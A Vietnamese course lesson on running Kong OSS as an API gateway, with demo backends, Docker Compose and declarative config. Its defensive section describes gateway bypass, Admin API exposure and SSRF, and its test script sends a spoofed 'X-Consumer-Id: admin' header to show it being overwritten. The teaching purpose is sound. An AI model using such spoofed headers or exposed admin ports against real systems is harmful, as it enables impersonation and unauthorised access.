<p><strong>Giờ xem đúng kịch bản đó viết bằng Kong OSS <code>kong:3.9</code> (chế độ DB-less — không cần CSDL):</strong> ngoài đời thật bạn không tự viết lại proxy Node bằng tay cho phần chia đường, kiểm vé và đếm lượt. Kong cho phép khai báo trọn vẹn service, route, consumer và plugin trong một tệp YAML duy nhất (<code>_format_version: "3.0"</code>) rồi bật bằng Docker Compose (ta sẽ cài và chạy chi tiết từ <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Bài 0.2</a> và <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Bài 1.1</a>). Vì tệp <code>01-mini-gateway.mjs</code> đóng cả hai service ngay sau khi tự chạy xong, trước tiên bạn chạy tệp <code>chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</code> ở một terminal riêng để giữ hai service backend sống liên tục:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</span>
<span class="tok-comment">// Chạy liên tục để giữ 2 service backend sống khi thử với Kong Docker Compose.</span>
<span class="tok-comment">// macOS / Windows Docker Desktop: node chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</span>
<span class="tok-comment">// Linux: BIND_HOST=172.17.0.1 (hoặc 0.0.0.0 kèm tường lửa chặn ngoài) node chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</span>
import http from 'node:http';

const HOST = process.env.BIND_HOST ?? '127.0.0.1';
const PORT_LABS = 21401;
const PORT_BOOKINGS = 21402;

function createService(name, payload) {
  return http.createServer((req, res) =&gt; {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({
      service: name,
      path: req.url,
      consumerUsername: req.headers['x-consumer-username'] ?? 'NONE',
      consumerId: req.headers['x-consumer-id'] ?? 'NONE',
      requestId: req.headers['x-request-id'] ?? 'NONE',
      ...payload,
    }));
  });
}

const labs = createService('labs-node', { rooms: ['Lab-A101', 'Lab-IoT-202'] });
const bookings = createService('bookings-spring', {
  bookings: [{ id: 'BK-01', room: 'Lab-A101', slot: '09:00-11:00' }],
});

labs.listen(PORT_LABS, HOST, () =&gt; console.log(&#96;labs-node listening on http://&#36;{HOST}:&#36;{PORT_LABS}&#96;));
bookings.listen(PORT_BOOKINGS, HOST, () =&gt; console.log(&#96;bookings-spring listening on http://&#36;{HOST}:&#36;{PORT_BOOKINGS}&#96;));

function shutdown() {
  labs.close();
  bookings.close();
  process.exit(0);
}
process.on('SIGINT', shutdown);
process.on('SIGTERM', shutdown);</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.yml — Kong OSS 3.9 chế độ DB-less</span>
<span class="tok-comment"># (đoạn này không chạy trong bài — cần Docker trên máy bạn; hành vi tương đương đã chạy ở demo Node phía trên)</span>
services:
  kong:
    image: kong:3.9
    environment:
      KONG_DATABASE: "off"
      KONG_DECLARATIVE_CONFIG: /kong/declarative/kong.yml
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      <span class="tok-comment"># Trong container Kong phải nghe 0.0.0.0 để Docker chuyển cổng từ máy chủ vào được;</span>
      <span class="tok-comment"># việc chặn máy ngoài truy cập Admin API nằm ở dòng publish "127.0.0.1:8001:8001" bên dưới.</span>
      KONG_ADMIN_LISTEN: "0.0.0.0:8001"
    extra_hosts:
      - "host.docker.internal:host-gateway"
    volumes:
      - ./kong.yml:/kong/declarative/kong.yml:ro
    ports:
      - "8000:8000"
      - "127.0.0.1:8001:8001"</code></pre>

<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — tệp khai báo chuẩn Kong 3.x (DB-less, mọi plugin đều là bản mã nguồn mở)</span>
<span class="tok-comment"># (đoạn này không chạy trong bài — cần Docker trên máy bạn; hành vi tương đương đã chạy ở demo Node phía trên)</span>
_format_version: "3.0"

services:
  - name: labs-service
    url: http://host.docker.internal:21401
    routes:
      - name: labs-route
        paths:
          - /api/labs
        strip_path: true

  - name: bookings-service
    url: http://host.docker.internal:21402
    routes:
      - name: bookings-route
        paths:
          - /api/bookings
        strip_path: true

consumers:
  - username: student-01
    keyauth_credentials:
      - key: key-student-01

plugins:
  - name: key-auth
    config:
      key_names:
        - x-api-key
  - name: rate-limiting
    config:
      minute: 3
      policy: local
  - name: correlation-id
    config:
      header_name: X-Request-Id
      echo_downstream: true</code></pre>

<p>Mở một terminal chạy <code>node chay/api-gateway-0-8-bat-dau-tai-day/backends.mjs</code>, rồi mở terminal thứ hai chạy <code>docker compose up</code>. Cần chú ý hai điểm mạng rất dễ vấp: (1) bên trong container phải đặt <code>KONG_ADMIN_LISTEN: "0.0.0.0:8001"</code> để Docker chuyển cổng từ máy chủ vào được (nếu Kong chỉ nghe <code>127.0.0.1</code> trong container thì cổng publish ra máy chủ sẽ không gọi được), còn việc chặn máy ngoài chạm Admin API nằm ở dòng publish <code>"127.0.0.1:8001:8001"</code>; (2) dòng <code>extra_hosts: ["host.docker.internal:host-gateway"]</code> giúp máy Linux phân giải được <code>host.docker.internal</code>, và riêng trên Linux bạn phải cho <code>backends.mjs</code> nghe ở địa chỉ container với tới được chứ không phải <code>127.0.0.1</code> (ví dụ IP bridge Docker như <code>BIND_HOST=172.17.0.1</code>, hoặc <code>BIND_HOST=0.0.0.0</code> đi kèm tường lửa chặn cổng 21401–21402 từ bên ngoài). Khi cả hai đã chạy, gọi thử <code>curl -i http://127.0.0.1:8000/api/labs/rooms</code> không kèm khoá sẽ nhận <code>401 Unauthorized</code>; thêm <code>-H "x-api-key: key-student-01"</code> sẽ nhận <code>200 OK</code> kèm các header <code>RateLimit-Limit</code>, <code>RateLimit-Remaining</code>, <code>X-RateLimit-Limit-Minute</code> và <code>X-Request-Id</code>; tới lượt thứ tư trong cùng phút sẽ nhận <code>429 Too Many Requests</code> kèm header <code>Retry-After</code>. <em>Khác biệt nhỏ về header so với demo Node:</em> trong demo mini ở trên ta đặt thẳng tên <code>student-01</code> vào <code>X-Consumer-Id</code> cho gọn, còn Kong thật đặt <code>X-Consumer-ID</code> là mã UUID nội bộ của consumer và đặt tên <code>student-01</code> vào <code>X-Consumer-Username</code> — vì vậy service phía sau Kong nên đọc <code>X-Consumer-Username</code> khi cần tên consumer. <em>Lưu ý phiên bản:</em> trang tài liệu chính thức <code>developer.konghq.com</code> hiện viết cho bản Kong Gateway có giấy phép mới hơn (danh sách phiên bản tới 3.17, ra 21/12/2026), nên một số plugin bạn thấy trên đó như <code>openid-connect</code>, <code>rate-limiting-advanced</code>, <code>proxy-cache-advanced</code>, <code>canary</code> hay <code>mtls-auth</code> thuộc bản trả phí, KHÔNG có trong ảnh mã nguồn mở <code>kong:3.9</code>. Khi học tới các bài đó (ví dụ canary ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-2-canary">Bài 6.2</a>), khoá này dùng đúng cách làm thuần mã nguồn mở (như chỉnh trọng số <code>weight</code> của target trong upstream) và luôn ghi rõ phần nào thuộc bản trả phí.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — nhét nghiệp vụ vào API Gateway (hoặc gắn gateway cho một monolith nhỏ chưa cần).</strong> Nhiều đội mới biết gateway hay hứng chí viết truy vấn CSDL, tính tiền hay trộn dữ liệu phức tạp ngay trong script của gateway. Làm vậy biến cổng vào thành một "monolith phân tán" khó test, ai sửa cũng sợ sập cả hệ thống. Gateway chỉ nên làm <em>chính sách tầng lưu lượng</em> (chia đường, xác thực, hạn mức, cache, CORS, đo đạc); mọi luật nghiệp vụ phải ở lại trong service.</p></div>

<h3>Khi cổng vào hỏng hoặc bị vượt — sự cố thật và góc kẻ xấu</h3>
<p>Vì mọi lưu lượng từ ngoài đi qua đúng một cánh cửa, có hai rủi ro lớn nhất bạn phải nhìn thấy ngay từ ngày đầu: <strong>một cấu hình sai có thể kéo sập toàn bộ hệ thống cùng lúc</strong>, và <strong>một khe hở quanh cửa giúp kẻ xấu vô hiệu hoá mọi hàng rào bảo vệ</strong>.</p>
<p><strong>Sự cố thật về cấu hình tầng biên — Meta (04/10/2021):</strong> theo chính bài kỹ thuật công bố của Meta (<em>"More details about the October 4 outage"</em>, 05/10/2021), một câu lệnh trong đợt bảo trì định kỳ đã vô tình cắt đứt kết nối mạng xương sống của Meta; công cụ kiểm tra tự động bị lỗi nên không chặn lệnh đó lại, dẫn tới hệ thống DNS tự rút toàn bộ quảng bá BGP và cả hệ thống biến mất khỏi Internet. Bài học áp thẳng vào API Gateway (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">Bài 8.1</a> phân tích kỹ): dù bạn chạy nhiều node dự phòng, <strong>một thay đổi cấu hình lỗi đẩy thẳng lên cổng vào vẫn có thể cắt đứt đường tới mọi service đang khoẻ mạnh</strong>. Vì thế cấu hình gateway bắt buộc nằm trong Git, qua bước kiểm tự động, chạy thử trên staging trước rồi mới lên production.</p>

<p><strong>Góc kẻ xấu 1 — Đi vòng cửa sau (Gateway Bypass) &amp; giả mạo header danh tính:</strong> nhìn lại dòng <code>BYPASS =&gt; HTTP 200</code> trong demo đầu tiên. Kẻ xấu bỏ qua cổng <code>21400</code>, gọi thẳng vào cổng <code>21402</code> của service đặt lịch — qua mặt hoàn toàn lớp kiểm API key (401), vượt luôn cửa xoay giới hạn lượt gọi (429) và không để lại một dòng nào trong sổ log của gateway! Nguy hiểm không kém: nếu service phía sau tin mù quáng vào header <code>X-Consumer-Id</code> mà gateway quên xoá giá trị do client tự gửi lên, kẻ xấu chỉ cần đính kèm <code>X-Consumer-Id: admin</code> để mạo danh quản trị viên.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Mũi đánh 1</span><span class="lz-t">Gọi thẳng cổng sau</span><span class="lz-d">Kẻ xấu quét cổng nội bộ <code>21402</code> và gọi trực tiếp, bỏ qua hết kiểm vé (401) và giới hạn lượt (429).</span></div>
  <div class="lz-step"><span class="lz-k">Mũi đánh 2</span><span class="lz-t">Giả mạo header</span><span class="lz-d">Kẻ xấu tự gửi <code>X-Consumer-Id: admin</code> qua gateway với hy vọng backend phía sau tin thẳng.</span></div>
  <div class="lz-step"><span class="lz-k">Cách phòng 1</span><span class="lz-t">Khoá mạng + dấu tin cậy</span><span class="lz-d">Không mở cổng service ra Internet; nhốt service trong mạng Docker nội bộ và bắt buộc mTLS (hai bên cùng trình chứng chỉ) hoặc bí mật nội bộ.</span></div>
  <div class="lz-step"><span class="lz-k">Cách phòng 2</span><span class="lz-t">Ghi đè header danh tính</span><span class="lz-d">Gateway xoá mọi header danh tính từ client và tự điền <code>X-Consumer-Id</code> theo khoá/JWT đã kiểm.</span></div>
</div>

<p>Chứng minh tận mắt cả hai cách phòng bằng tệp chạy thật thứ hai — <code>chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</span>
<span class="tok-comment">// Chạy thử bằng Node 22+: node chay/api-gateway-0-8-bat-dau-tai-day/02-block-bypass.mjs</span>
import http from 'node:http';

const PORT_GW = 21405;
const PORT_SVC = 21406;
const INTERNAL_SECRET = 'internal-gw-hop-secret-demo';

<span class="tok-comment">// Service phía sau CHỈ tin request có dấu xác nhận nội bộ từ gateway</span>
<span class="tok-comment">// (ở production: mạng Docker riêng không publish port + tường lửa/mTLS)</span>
const bookingService = http.createServer((req, res) =&gt; {
  if (req.headers['x-gateway-secret'] !== INTERNAL_SECRET) {
    res.writeHead(403, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Direct access denied: must come via gateway' }));
    return;
  }
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({
    ok: true,
    trustedConsumer: req.headers['x-consumer-id'],
    spoofAttemptSeenByService: req.headers['x-consumer-id'] === 'admin',
  }));
});

<span class="tok-comment">// Gateway xác minh API key và GHI ĐÈ (không tin) header X-Consumer-Id từ client</span>
const gateway = http.createServer(async (req, res) =&gt; {
  if (req.headers['x-api-key'] !== 'key-student-01') {
    res.writeHead(401, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ error: 'Unauthorized' }));
    return;
  }
  const upstream = await fetch(&#96;http://127.0.0.1:&#36;{PORT_SVC}/bookings&#96;, {
    headers: {
      'x-gateway-secret': INTERNAL_SECRET,
      'x-consumer-id': 'student-01', <span class="tok-comment">// ghi đè mọi giá trị giả mạo từ client</span>
    },
  });
  res.writeHead(upstream.status, { 'Content-Type': 'application/json' });
  res.end(await upstream.text());
});

const listen = (srv, port) =&gt; new Promise((ok) =&gt; srv.listen(port, '127.0.0.1', ok));
const close = (srv) =&gt; new Promise((ok) =&gt; srv.close(ok));
const guard = setTimeout(() =&gt; process.exit(1), 15_000);
guard.unref();

try {
  await Promise.all([listen(bookingService, PORT_SVC), listen(gateway, PORT_GW)]);

  const direct = await fetch(&#96;http://127.0.0.1:&#36;{PORT_SVC}/bookings&#96;);
  console.log(&#96;1. Goi thang service (bo qua gateway) =&gt; HTTP &#36;{direct.status} &#36;{await direct.text()}&#96;);

  const spoof = await fetch(&#96;http://127.0.0.1:&#36;{PORT_GW}/bookings&#96;, {
    headers: { 'x-api-key': 'key-student-01', 'x-consumer-id': 'admin' },
  });
  console.log(&#96;2. Gia mao X-Consumer-Id: admin qua gateway =&gt; HTTP &#36;{spoof.status} &#36;{await spoof.text()}&#96;);
} finally {
  clearTimeout(guard);
  await Promise.all([close(gateway), close(bookingService)]);
}</code></pre>
<div class="out">1. Goi thang service (bo qua gateway) =&gt; HTTP 403 {"error":"Direct access denied: must come via gateway"}
2. Gia mao X-Consumer-Id: admin qua gateway =&gt; HTTP 200 {"ok":true,"trustedConsumer":"student-01","spoofAttemptSeenByService":false}</div>

<p><strong>Góc kẻ xấu 2 — Lộ cổng Admin API (<code>8001</code>) ra Internet:</strong> cổng proxy mặc định của Kong là <code>8000</code> (HTTP) và <code>8443</code> (HTTPS), còn <strong>Admin API</strong> nghe ở <code>8001</code>/<code>8444</code> và mặc định CHỈ nghe trên <code>127.0.0.1</code>. Nếu ai đó đặt <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> và mở cổng <code>8001:8001</code> ra mọi địa chỉ máy chủ (thay vì giới hạn <code>127.0.0.1:8001:8001</code>) mà không khoá, người ngoài có thể tắt plugin xác thực, tự cấp API key mới, hoặc tạo route trỏ vào IP nội bộ để đánh <strong>SSRF</strong> (lừa máy chủ gọi giúp vào các địa chỉ nội bộ mà từ bên ngoài không chạm tới được). Cách gia cố toàn diện nằm ở <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-2-tan-cong">Bài 8.2</a> và <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-3-bao-mat-admin">Bài 8.3</a>.</p>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — nghĩ rằng cứ dựng API Gateway ở ngoài là service bên trong tự động an toàn.</strong> Nếu tệp Docker Compose trên VPS công khai vừa mở <code>8000:8000</code> cho Kong vừa mở <code>8080:8080</code> cho Spring Boot, kẻ xấu gọi thẳng <code>:8080</code> là mọi luật trong Kong trở thành vô nghĩa. Luôn đặt service phía sau trong mạng nội bộ không mở cổng ra ngoài, kiểm dấu tin cậy từ gateway và xoá sạch mọi header danh tính do client tự bịa.</p></div>

<h3>Học xong làm được gì, cần biết gì trước và bản đồ khoá học</h3>
<p>Học hết khoá này, bạn làm chủ trọn vẹn các đầu việc sau:</p>
<ul>
  <li>Giải thích API Gateway bằng lời đời thường và bảo vệ rõ ràng khi nào hệ thống <strong>không</strong> cần dùng nó.</li>
  <li>Chạy Kong OSS <code>kong:3.9</code> bằng Docker Compose chế độ DB-less, khai báo service, route và upstream trong Git.</li>
  <li>Bật xác thực (API key, JWT, OAuth2), giới hạn lượt gọi phân tán bằng Redis, cache phản hồi và CORS tập trung ở tầng gateway.</li>
  <li>Ghi access log sạch (không lộ token), dựng dashboard độ trễ Prometheus/Grafana, gắn mã lần vết, đánh phiên bản API và triển khai canary an toàn.</li>
  <li>Chọn có căn cứ giữa Kong, Nginx thuần, AWS API Gateway, Apigee và Spring Cloud Gateway — và trả lời vững câu hỏi gateway, rate limiter trong phỏng vấn System Design.</li>
</ul>
<p><strong>Vị trí việc làm cần trực tiếp kỹ năng này:</strong> <strong>Backend Developer</strong> (Node.js / Spring Boot), <strong>Platform Engineer</strong> và <strong>DevOps Engineer</strong> — rất sát thực tế kỳ thực tập tại nhiều công ty outsourcing/sản phẩm có hệ nhiều service dùng Kong, Nginx hoặc AWS API Gateway.</p>

<p><strong>Kiến thức nền và bản đồ liên kết trên web:</strong></p>
<table>
  <thead>
    <tr><th>Giai đoạn</th><th>Khoá học &amp; lộ trình</th><th>Kết nối cụ thể</th></tr>
  </thead>
  <tbody>
    <tr><td><strong>Nên học trước</strong></td><td><a href="/courses/api-design">API Design</a> · <a href="/courses/nginx">Nginx</a> · <a href="/courses/authentication">Authentication</a> · <a href="/courses/docker">Docker</a></td><td>Nắm chắc HTTP, reverse proxy, bản chất JWT/OAuth và chạy Docker Compose. (Kèm <a href="/courses/nodejs">Node.js</a> hoặc <a href="/courses/spring-boot">Spring Boot</a> để viết service phía sau.)</td></tr>
    <tr><td><strong>Học kèm rất hợp</strong></td><td><a href="/courses/redis">Redis</a> · <a href="/courses/observability-monitoring">Observability</a> · <a href="/courses/log-tu-a-den-z">Log từ A–Z</a> · <a href="/courses/system-design">System Design</a></td><td>Đếm lượt tập trung bằng Redis (Ch 3), đọc log &amp; lần vết ở cổng (Ch 5), và thiết kế rate limiter phỏng vấn (<a href="/courses/system-design/learn?lessonSlug=sysd-5-4-dat-dau">System Design 5.4</a>).</td></tr>
    <tr><td><strong>Học tiếp sau khoá</strong></td><td><a href="/courses/kubernetes">Kubernetes</a> · <a href="/courses/software-architecture">Software Architecture</a> · <a href="/courses/ddos-protection">DDoS Protection</a> · <a href="/courses/distributed-systems">Distributed Systems</a></td><td>Ingress/Gateway API trên cụm, kiến trúc BFF/service mesh, phòng thủ DDoS/WAF ở biên và chịu lỗi phân tán (bốn khoá này đang mở rộng nội dung — bạn sẽ học kỹ tiếp khi tới giai đoạn đó).</td></tr>
    <tr><td><strong>Lộ trình tổng thể</strong></td><td><a href="/roadmap/backend">Backend</a> · <a href="/roadmap/system-design">System Design</a> · <a href="/roadmap/devops">DevOps</a></td><td>Xem vị trí của tầng API Gateway trong hành trình kỹ sư phần mềm đầy đủ.</td></tr>
  </tbody>
</table>

<p><strong>Bản đồ khoá học &amp; dự án xuyên suốt — "Cổng vào LabFlow":</strong> cuối mỗi chương có một bài Lab kiêm <strong>mốc dự án</strong> để bạn lắp thêm từng viên gạch vào cùng một cổng vào. Đề tài mặc định là <strong>Cổng vào LabFlow</strong>: một gateway Kong đứng trước ba service — service phòng lab (Node.js), service đặt lịch (Spring Boot) và service thông báo. (Riêng phần ghép vào dự án LabFlow AI của chính bạn, mỗi mốc sẽ chỉ nêu yêu cầu, tiêu chí đạt và gợi ý thiết kế chứ KHÔNG viết sẵn lời giải trọn gói để sản phẩm thật sự do tay bạn làm chủ.)</p>

<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">0</span><div class="lz-nbody"><div class="lz-ntitle">Mục 0 — Vì sao cần gateway &amp; cài Kong</div><div class="lz-nsub">Hình ảnh đời thường, khi nào KHÔNG cần, so 4 tầng (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">0.1</a>), chạy Kong Docker Compose (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">0.2</a>).</div></div></div>
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Chương 1 — Chia đường, upstream &amp; GitOps (Mốc 1)</div><div class="lz-nsub">Service, route, cân bằng tải, kiểm sức khoẻ, cấu hình khai báo &amp; decK (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">1.1</a>–1.4).</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Chương 2 — Xác thực &amp; phân quyền ở cửa (Mốc 2)</div><div class="lz-nsub">API key, kiểm JWT một chỗ, vai trò OAuth2/OIDC, ACL và khoá cửa sau (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-2-1-key-auth">2.1</a>–2.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chương 3 — Giới hạn lượt gọi &amp; hạn mức (Mốc 3)</div><div class="lz-nsub">Bốn thuật toán, đếm chung trên Redis, gói Free/Pro, giới hạn kích thước &amp; chống lạm dụng (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-3-1-thuat-toan">3.1</a>–3.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Chương 4 — Biến đổi, cache, CORS &amp; BFF (Mốc 4)</div><div class="lz-nsub">Sửa header, <code>proxy-cache</code>, đặt CORS một chỗ, timeout và gộp dữ liệu BFF (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-4-1-bien-doi">4.1</a>–4.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Chương 5 — Quan sát từ cổng vào (Mốc 5)</div><div class="lz-nsub">Log tập trung không lộ token, dashboard p95 Prometheus/Grafana, lần vết &amp; cảnh báo (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-5-1-log">5.1</a>–5.5).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Chương 6 — Versioning &amp; phát hành an toàn (Mốc 6)</div><div class="lz-nsub">Đánh phiên bản API, chia lưu lượng canary bằng trọng số &amp; quay lui, retry và circuit breaker (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-6-1-versioning">6.1</a>–6.4).</div></div></div>
  <div class="lz-node"><span class="lz-badge">7–9</span><div class="lz-nbody"><div class="lz-ntitle">Chương 7–9 — Chọn công cụ, bảo mật, phỏng vấn &amp; Dự án cuối</div><div class="lz-nsub">So Kong/Nginx/AWS/Apigee (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-7-4-bang-chon">7.4</a>), sự cố &amp; gia cố (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-8-1-diem-chet">8.1</a>–8.3), phỏng vấn (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-1-phong-van">9.1</a>) &amp; <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-9-2-capstone">Dự án cuối 9.2</a>.</div></div></div>
</div>

<p><strong>Chọn đề tài dự án xuyên suốt (4 biến thể gợi ý + ô tự chọn):</strong></p>
<ul>
  <li><strong>Mặc định — Cổng vào LabFlow:</strong> Kong đứng trước service phòng lab (Node.js), service đặt lịch (Spring Boot) và service thông báo.</li>
  <li><strong>Biến thể 1 — API Thời tiết / Tỉ giá bán theo gói:</strong> hai gói Free và Pro dùng API key, hạn mức lượt gọi khác nhau, cache phản hồi và dashboard thống kê theo consumer.</li>
  <li><strong>Biến thể 2 — Cổng đặt vé sự kiện / đặt phòng homestay:</strong> tách Catalog, Booking và Payment giả lập, kiểm JWT ở cổng và triển khai canary cho bản tìm kiếm v2.</li>
  <li><strong>Biến thể 3 — Cổng BFF cho nền tảng học trực tuyến (Web + Mobile):</strong> tách đường web/mobile, bật CORS riêng cho web, cache bài học công khai và gắn correlation ID.</li>
  <li><strong>Biến thể 4 — Cổng thương mại điện tử mini:</strong> ba service Product, Cart, Order có giới hạn kích thước request, hạn mức từng đối tác và khoá chặt mạng nội bộ.</li>
  <li><strong>Biến thể 5 — Ô tự chọn của riêng bạn:</strong> lấy chính hệ thống 2–3 service bạn đang làm cho đồ án nhóm, dự án cá nhân hoặc chuẩn bị thực tập để gắn từng mốc của khoá học vào.</li>
</ul>
<div class="callout ok"><p><strong>Việc làm ngay hôm nay:</strong> hãy chọn và <strong>đăng ký đề tài dự án cuối khoá của bạn</strong> (ghi rõ tên đề tài và 2–3 service phía sau) trước khi sang bài kế tiếp, để tới Chương 9 bạn có một kho mã gateway chuẩn production bỏ thẳng vào CV.</p></div>

<h3>Ở công ty làm thế nào</h3>
<ul>
  <li><strong>Cấu hình gateway nằm trong Git và có người review:</strong> tệp khai báo <code>kong.yml</code> / <code>decK</code> được quản lý như mã nguồn thật, chạy kiểm cú pháp tự động trong CI và qua Pull Request trước khi gộp.</li>
  <li><strong>Luôn thử trên staging trước khi lên production:</strong> không chỉnh tay trực tiếp trên production để tránh một dòng route sai cắt toàn bộ lưu lượng khách thật.</li>
  <li><strong>Admin API tuyệt đối không mở ra Internet:</strong> trên Kong OSS (<code>kong:3.9</code>), chỉ nghe <code>127.0.0.1</code> hoặc mạng quản trị sau VPN/tường lửa (phân quyền RBAC cho Admin API chỉ có ở bản Enterprise trả phí).</li>
  <li><strong>Mỗi client một consumer và khoá có hạn, thu hồi được:</strong> không bao giờ cấp chung một API key cho nhiều đối tác; khi một khoá lộ, thu hồi đúng khoá đó mà không ảnh hưởng người khác.</li>
  <li><strong>Theo dõi độ trễ p95 và tỉ lệ 5xx theo từng route:</strong> đặt cảnh báo theo từng service để khi sự cố nổ ra biết ngay trong vài giây là gateway nghẽn hay một backend cụ thể đang chết.</li>
  <li><strong>Triển khai canary luôn có tiêu chí quay lui viết sẵn:</strong> trước khi chuyển 5% lưu lượng sang bản mới, cả đội chốt trước ngưỡng lỗi hoặc độ trễ nào thì kéo trọng số về 0% ngay lập tức.</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>[Intern / Fresher — thực tập] "API Gateway khác gì Reverse Proxy và Load Balancer? Khi nào bạn sẽ KHÔNG dùng API Gateway?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Reverse proxy chuyển tiếp HTTP và giấu máy chủ nội bộ; load balancer chia tải giữa nhiều bản sao giống nhau của cùng một service; còn API Gateway là reverse proxy cộng thêm việc của tầng API (chia đường sang nhiều service khác nhau, xác thực, giới hạn lượt gọi, cache, CORS, đo đạc). Em sẽ KHÔNG lắp gateway riêng nếu hệ thống chỉ là một monolith nhỏ gọn — lúc đó Nginx thuần cộng middleware trong app nhẹ, nhanh và ít chỗ hỏng hơn.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Nếu một trang như cuongthai.com đang có một backend Express chạy sau Nginx, dấu hiệu cụ thể nào cho thấy đã tới lúc cần chuyển sang Kong?"
    <br /><em>Lỗi trả lời hay gặp:</em> Khẳng định "hệ thống hiện đại nào cũng bắt buộc có API Gateway" mà không cân nhắc chi phí vận hành và độ trễ cộng thêm.</li>
  <li><strong>[Intern / Fresher → 1 năm] "Vì sao nên kiểm API key hoặc JWT ở gateway thay vì trong từng service, và làm sao chặn kẻ xấu đi vòng bỏ qua gateway?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Kiểm một lần ở cửa giúp tránh lặp lại mã bảo mật ở nhiều ngôn ngữ (Node.js, Spring Boot) và chặn request rác trước khi nó tiêu tốn CPU hay kết nối CSDL của backend. Để chặn đi vòng, service phía sau không được mở cổng công khai ra Internet — phải nhốt trong mạng nội bộ và chỉ tin lưu lượng đi từ gateway (tường lửa, bí mật nội bộ hoặc mTLS — hai bên cùng trình chứng chỉ).
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Sau khi gateway kiểm token và gửi header <code>X-Consumer-Id</code> xuống service, làm sao ngăn client tự gửi sẵn <code>X-Consumer-Id: admin</code> từ ngoài vào?"
    <br /><em>Lỗi trả lời hay gặp:</em> Quên bước gateway phải xoá/ghi đè mọi header danh tính đến từ client trước khi chuyển tiếp xuống service.</li>
  <li><strong>[1–2 năm · System Design] "Hãy thiết kế bộ giới hạn lượt gọi (rate limiter) ở tầng API Gateway khi hệ thống chạy 3 node gateway song song."</strong>
    <br /><em>Câu trả lời mẫu:</em> Đếm trong RAM riêng từng node sẽ lệch vì request của cùng một user chia ra cả 3 node. Cần gom bộ đếm về một kho chung nhanh như Redis (dùng thao tác nguyên tử / script Lua cho token bucket hoặc sliding window), trả mã <code>429 Too Many Requests</code> kèm <code>Retry-After</code> và header <code>RateLimit-*</code>, đồng thời chọn rõ chính sách khi Redis sập: <strong>fail-open</strong> (kho đếm hỏng thì mở cửa cho request đi qua) hay <strong>fail-closed</strong> (kho đếm hỏng thì đóng cửa chặn lại).
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Với endpoint đăng nhập so với endpoint đọc danh sách công khai, bạn chọn fail-open hay fail-closed khi Redis mất kết nối?"
    <br /><em>Lỗi trả lời hay gặp:</em> Chỉ mô tả đếm trong bộ nhớ một máy, bỏ qua bài toán nhiều node và tình huống Redis gặp sự cố.</li>
  <li><strong>[3+ năm · Senior / Platform] "API Gateway là điểm chết duy nhất (SPOF). Bạn thiết kế nó chịu lỗi thế nào, và bạn chọn giữa Kong, Nginx, AWS API Gateway hay Apigee theo tiêu chí nào?"</strong>
    <br /><em>Câu trả lời mẫu:</em> Chạy nhiều node gateway không trạng thái (như Kong DB-less) sau load balancer dự phòng qua nhiều vùng sẵn sàng, giữ cấu hình trong Git kèm kiểm thử trên staging để tránh sập toàn cục do cấu hình lỗi, và theo dõi p95/5xx theo từng route. Chọn Nginx thuần cho monolith gọn, Kong OSS khi muốn tự chủ nhiều service không lệ thuộc cloud, AWS API Gateway cho serverless trả theo lượt gọi, và Apigee cho nhu cầu quản trị/thương mại hoá API doanh nghiệp.
    <br /><em>Câu hỏi đào sâu "vì sao":</em> "Chạy ba node gateway cứu được khi một máy hỏng phần cứng — nhưng vì sao nó KHÔNG cứu được khi đẩy nhầm một tệp cấu hình lỗi?"
